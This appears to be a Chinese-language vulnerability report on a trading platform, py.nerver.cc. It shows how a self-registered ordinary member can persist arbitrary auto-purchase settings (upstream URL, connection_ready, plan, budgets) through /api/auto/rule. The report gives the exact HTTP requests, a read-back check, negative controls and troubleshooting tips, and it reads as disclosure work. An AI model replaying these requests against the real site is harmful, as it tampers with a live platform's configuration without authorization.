# py.nerver.cc /api/auto/rule 普通会员自设自动采购上游连接与预算参数

## 1. 前置条件

- 目标：`https://py.nerver.cc`（自研虚拟商品/额度交易平台，API 前缀 `/api`）
- 一个自助注册的普通会员会话：
  `POST /api/register` 仅需 `username` + `password`，无验证码、无邮箱验证，200 直接下发会话 Cookie
- 无需任何余额、无需管理员权限（实测 `role=member`、`balance=0.00`）

## 2. 复现（3 发请求）

### 步骤 0：自助注册拿普通会话

```http
POST /api/register HTTP/1.1
Host: py.nerver.cc
Content-Type: application/json

{"username":"probe<rand>","password":"<STRONG_PASS>"}
```

响应：`HTTP 200` + `Set-Cookie` 会话。

### 步骤 1：写入自动采购规则

```http
POST /api/auto/rule HTTP/1.1
Host: py.nerver.cc
Content-Type: application/json
Cookie: <普通会员会话>

{
  "target_platform": "http://127.0.0.1:9999/probe",
  "connection_ready": 1,
  "connection_url": "http://127.0.0.1:9999/probe",
  "base_url": "http://127.0.0.1:9999/probe",
  "api_key": "probe-key-123",
  "enabled": 1,
  "trigger_below": 99,
  "refill_to": 99,
  "batch_size": 99,
  "max_unit_price_cents": 1,
  "daily_budget_cents": 1,
  "plan": "plus"
}
```

响应：`HTTP 200`

```json
{"rule":{"user_id":"<本人 UUID>","enabled":1,"target_platform":"http://127.0.0.1:9999/probe","connection_ready":1,"trigger_below":99,"refill_to":99,"batch_size":99,"interval_minutes":10,"condition_mode":"manual","max_unit_price_cents":1,"daily_budget_cents":1,"spent_today_cents":0,"plan":"plus","updated_at":"..."}}
```

### 步骤 2：回读验证持久化（关键判据）

```http
GET /api/auto/rule HTTP/1.1
Host: py.nerver.cc
Cookie: <普通会员会话>
```

响应：`HTTP 200`，`rule.connection_ready=1`、`rule.target_platform` 与写入值逐字符一致。

## 3. 两次写入证明「无白名单 / 无格式校验」

| 写入值 | 结果 |
|---|---|
| `"target_platform":"sub2api"`（合法上游名） | 200，GET 回读一致 |
| `"target_platform":"http://127.0.0.1:9999/probe"`（任意 URL / 内网 loopback） | 200，GET 回读一致 |

即：服务端对 `target_platform` 既不做枚举白名单，也不做 URL 格式/可解析性校验，原样落库。

同时可由普通会员自设的字段（全部随请求落库并回读）：

`connection_ready` / `enabled` / `connection_url` / `base_url` / `api_key` /
`trigger_below` / `refill_to` / `batch_size` / `interval_minutes` / `condition_mode` /
`max_unit_price_cents` / `daily_budget_cents` / `plan`

`connection_ready` 本应由服务端在真实连通测试通过后置位，`plan` 本应与付费档位绑定，
此处均可由客户端直接指定 —— 典型的字段级授权缺失 + 批量赋值。

## 4. 阴性对照（说明是接口漏挂，不是站点整体无鉴权）

同一普通会员账号：

- `POST /api/purchase`（余额 0）→ `402` 「可用余额不足」
- `POST /api/settlement/payout` → `400` 「未达到申请门槛 ¥100.00」
- `POST /api/inventory/upload` 传他人 `merchant_id`/`user_id` → 被忽略，落库仍为本人 `merchant_u_<本人>`
- `/api/admin/*` → `401` / `404`

结论：支付闸门、结算门槛、库存归属、后台鉴权都正常生效，唯独 `/api/auto/rule`
的自动采购配置字段没有被同样的规则约束。

## 5. 危害边界与证伪条件

- 影响：普通会员可把平台「自动采购 / 自动补货」的上游连接指向任意地址
  （内网 loopback、外部验证者主机、伪造上游），并自设批量、单价上限与每日预算，
  影响自动补货链路与预算控制。
- **未证明的部分**：`POST /api/auto/run` 在本次测试中未观测到对 `target_platform`
  的实际出站请求（站点无健康库存 / 无可用连接，auto run 未产生可售库存）。
  因此**不宣称 SSRF 已触发**，仅确认「配置可被普通用户任意写入并持久化」。
- 定级 medium 而非 high 的原因即在此。若后续补货链路确有出站，可直接升级为
  SSRF / 上游 `api_key` 外泄。
- 证伪条件：`GET /api/auto/rule` 读回的 `connection_ready=0` 或 `target_platform`
  不等于写入值，则本结论不成立。实测读回一致。

## 6. 失败时的常见原因

- 回读被重置 / `connection_ready=0` → 该部署已加归一化或白名单（目标已修复或版本不同）。
- `401/403` → 会话失效，或 Cookie 域名范围不匹配（子域之间不共享）。
- `404` → 路径变更，先从前端 bundle 或站点配置接口重新确认真实路径。
- 响应体异常/超时 → 本机代理干扰，改用 `curl --noproxy '*'` 直连。
- **只用写侧响应定案** 是最常见误判：必须以 GET 回读为准，并配合上述阴性对照。